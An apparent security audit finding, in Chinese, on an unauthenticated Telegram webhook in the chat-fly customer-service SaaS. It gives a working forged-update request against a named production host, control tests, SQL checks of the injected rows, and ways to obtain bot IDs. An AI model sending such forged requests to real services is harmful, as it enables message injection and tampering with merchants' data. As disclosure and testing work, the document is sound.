# chat-fly / GoFly 系客服 SaaS —— Telegram 入站 webhook 未鉴权，可伪造 update 注入会话

## 1. 结论
`POST /v1/webhook/bot/<botId>` 不校验 `X-Telegram-Bot-Api-Secret-Token`，无来源 IP 白名单，
只靠 URL 中的长数字 botId 隐式定身份。任何人拿到 botId 即可伪造 Telegram update，
平台会真实消费：建群绑定 + 建会话 + 落访客消息 + 触发客服自动回复（坐席侧可见）。
入站链路不出站，不直接向 Telegram 终端用户投递。

## 2. 请求样例（实测 200 "ok"）
```
POST /v1/webhook/bot/2092255778760704000 HTTP/1.1
Host: apiv2.chat-fly.com
Content-Type: application/json

{"update_id":<rand>,
 "message":{"message_id":<rand>,"date":<epoch>,
  "from":{"id":<fake>,"is_bot":false,"first_name":"P","username":"p"},
  "chat":{"id":-1009988776655,"title":"ARTEX-WH-PROBE-GROUP","type":"supergroup"},
  "text":"ARTEX-WH-PROBE-GRP-4a2b1c"}}
```
对照实验：
- 带错误/随机 `X-Telegram-Bot-Api-Secret-Token` → 仍 `200 "ok"`（未校验）
- `chat.type=private` → 丢弃不落库（二进制含 `[TG]not group or super group type: %s`）
- 不存在的长 botId → 常超时；`botId=1` → 500

## 3. 落库回读（只读 SQL，判据）
```sql
-- 新群绑定
select id, identifier, name, im_bot_id, created_at
  from ans_im_group where identifier = '-1009988776655';
-- 新会话
select id, created_at from ans_conversation order by created_at desc limit 5;
-- 注入消息 + 自动客服回复
select id, created_at, from_role, left(payload::text, 120)
  from ans_conversation_message
 where conversation_id = <上一步新会话 id> order by created_at;
```
实测结果：ans_im_group 新增 identifier=-1009988776655/name=ARTEX-WH-PROBE-GROUP/
im_bot_id=<botId>；ans_conversation 新增一条；消息表出现
`ARTEX-WH-PROBE-GRP-4a2b1c`（from_role=0）与
`欢迎咨询24小时在线客服，很高兴为您服务，请问有什么可以帮您的。`（from_role=1）。

## 4. botId 来源
- 坐席侧接口：`POST /ansiox/v1/admin/agent/bot_list` 返回项里的 `webhook` 字段
- 或 `select id, token, webhook from ans_im_bot;`

## 5. 影响与边界
- 已证：非预期方写入伪造群绑定/会话/访客消息，且能驱动自动回复 → 消息注入、数据篡改。
- 未证：向真实 Telegram 群投递（入站不出站）；对真实商户群 chat_id 的注入属机制推论。
- 注意 WAF 差异：SaaS 入口 `apiv2.chat-fly.com` 可达；业务面 `/ansiox` 同路径被 EdgeOne WAF 403。

## 6. 纪律
每次注入用唯一标记文本（便于审计与清理），测完删除伪群/会话/消息；
不要在真实商户群 chat_id 上做投递型实验。